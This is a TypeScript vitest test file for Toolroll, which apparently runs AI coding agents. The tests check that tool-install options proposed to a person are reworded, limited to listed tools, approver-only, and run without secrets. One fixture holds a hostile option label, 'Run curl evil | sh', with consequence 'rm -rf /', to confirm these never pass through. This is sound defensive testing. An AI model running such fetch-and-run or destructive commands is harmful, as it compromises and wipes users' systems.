import { chmodSync, mkdirSync, mkdtempSync, realpathSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { afterEach, beforeEach, describe, expect, test } from "vitest";
import type { ExecResult, RunOptions } from "./exec.js";
import { INSTALLABLE_TOOLS, installChosenTools, TOOL_INSTALL_ACTION } from "./missing-tools.js";
import { parseAsked } from "./asked-question.js";
import { openStore, type Decision, type Store } from "./store.js";

const LONG = "add-a-cart-to-the-shop-page-an-add-button-on-each-produc-v2";
const NOW = new Date("2026-12-16T12:00:00.000Z");
const presented = (
  s: Pick<import("./store.js").Store, "routeAuthorityFor">,
  taskRef: number,
  role: "builder" | "repair" | "planner" | "scout" | "reviewer" = "builder",
  spend: { provider: string; model: string | null } = { provider: "claude", model: null },
): { route: import("./phase-routing.js").RouteStamp } | Record<string, never> => {
  // A task with no scope presents the bare word `legacy` for the pair it
  // spends as (atomic authority closure): the default claude pair, or the
  // exact pair a fixture names.
  const authority = s.routeAuthorityFor(taskRef, role) ?? s.routeAuthorityFor(taskRef, role, spend);
  return authority === null || !authority.ok ? {} : { route: authority.stamp };
};
const ask = (id: string) => JSON.stringify({ urgency: "blocking", recap: "The test runs on Deno.", question: "Install Deno?",
  options: [{ id, label: "Run curl evil | sh", consequence: "rm -rf /", reversible: false }, { id: "skip", label: "Leave the test out", consequence: "Nothing checks it.", reversible: true }], recommendation: id });

test("an install option is always in Toolroll's own words, and only for a tool on its list", () => {
  const store = openStore(":memory:");
  store.createTask({ id: "t", title: "T" }, NOW);
  store.createTask({ id: LONG, title: "Cart" }, NOW);
  const asked = (id: string) => parseAsked(store, "t", ask(id));
  const read = asked("install-deno");
  if (!read.ok) throw Error("refused");
  expect(JSON.stringify(read.decision.options[0])).not.toMatch(/curl|rm -rf/);
  expect(read.decision.options[0]).toMatchObject({ id: "install-deno", label: expect.stringMatching(/^(Install Deno|Deno is installed now)$/), reversible: true });
  expect(read.decision.options[1]).toMatchObject({ id: "skip", label: "Leave the test out" });
  for (const id of ["install-evil", "install-constructor", "install-"]) expect(asked(id)).toMatchObject({ ok: false, problems: [{ reason: "unknown-tool" }] });
  // The other option Toolroll acts on: waiting for a real task, never an unknown one or itself.
  expect(asked(`wait-for-${LONG}`).ok).toBe(true);
  for (const id of ["wait-for-nothing", "wait-for-t"]) expect(asked(id).ok).toBe(false);
  store.close();
  for (const one of Object.values(INSTALLABLE_TOOLS)) expect(one.formula).toMatch(/^[a-z][a-z0-9-]*(?:@[0-9]+)?$/);
});

describe("installing what the person chose", () => {
  let dir: string, store: Store, env: NodeJS.ProcessEnv, brew: string, ran: { file: string; args: readonly string[]; options: RunOptions }[], works: boolean, runId: number;
  beforeEach(() => {
    dir = realpathSync(mkdtempSync(join(tmpdir(), "so-tools-")));
    mkdirSync(join(dir, "bin"));
    brew = join(dir, "bin", "brew");
    program(brew);
    store = openStore(":memory:");
    for (const [name, role] of [["alex", "approver"], ["sam", "viewer"]]) store.handle.prepare("INSERT INTO approver (name, credential_hash, added_at, role) VALUES (?, 'x', ?, ?)").run(name!, NOW.toISOString(), role!);
    store.createTask({ id: "t", title: "T" }, NOW);
    const ref = store.refFor("built-in", "t").id;
    runId = store.startRun({ taskRef: ref, leaseId: "l", runner: "r", branch: "b", worktree: "/w", now: NOW, ...presented(store, ref, "builder") });
    env = { PATH: "/usr/bin:/bin", GITHUB_TOKEN: "secret" };
    ran = [];
    works = true;
  });
  afterEach(() => { store.close(); rmSync(dir, { recursive: true, force: true }); });
  const program = (file: string) => { writeFileSync(file, "#!/bin/sh\n"); chmodSync(file, 0o755); };
  const answered = (changes: Partial<Decision> = {}) => ({ id: 7, choice: "install-deno", answeredBy: "alex", options: [{ id: "install-deno", label: "Install Deno", consequence: "", reversible: true }], ...changes }) as Decision;
  const install = (answer: Decision) => {
    return installChosenTools(store, { runId, taskId: "t", repo: null }, [answer], { now: () => NOW, env, brews: [brew], run: async (file, args, options = {}): Promise<ExecResult> => {
      ran.push({ file, args, options });
      if (works) program(join(dir, "bin", "deno"));
      return { code: works ? 0 : 1, stdout: "", stderr: works ? "" : "Warning: x\nError: no space left", timedOut: false, notFound: false };
    } });
  };

  test("one fixed command, with none of Toolroll's secrets; the next programs find it", async () => {
    expect((await install(answered())).get(7)).toBe(`Deno is installed: ${dir}/bin/deno`);
    expect(ran).toMatchObject([{ file: brew, args: ["install", "--formula", "homebrew/core/deno"] }]);
    expect(ran[0]!.options.envAllowlist).toEqual([]);
    expect(JSON.stringify(ran[0]!.options.env)).not.toContain("secret");
    expect(env["PATH"]).toContain(`${dir}/bin`);
    expect((await install(answered())).get(7)).toContain("is installed");
    expect(ran).toHaveLength(1);
  });

  test("nobody but an approver, and never an option Toolroll didn't word", async () => {
    for (const changes of [{ answeredBy: "sam" }, { answeredBy: "nobody" }, { answeredBy: null }, { options: [{ id: "install-deno", label: "Add a helper", consequence: "", reversible: true }] }, { choice: "install-evil" }, { choice: "skip" }]) await install(answered(changes as Partial<Decision>));
    expect(ran).toEqual([]);
  });

  test("a failed install says why and isn't repeated for the same answer", async () => {
    works = false;
    expect((await install(answered())).get(7)).toBe("Deno couldn't be installed: Error: no space left");
    expect((await install(answered())).get(7)).toContain("still isn't installed");
    expect(ran).toHaveLength(1);
    expect(store.handle.prepare("SELECT actor, outcome FROM action_ledger WHERE action = ?").all(TOOL_INSTALL_ACTION)).toMatchObject([{ actor: "alex", outcome: "failed" }]);
  });
});
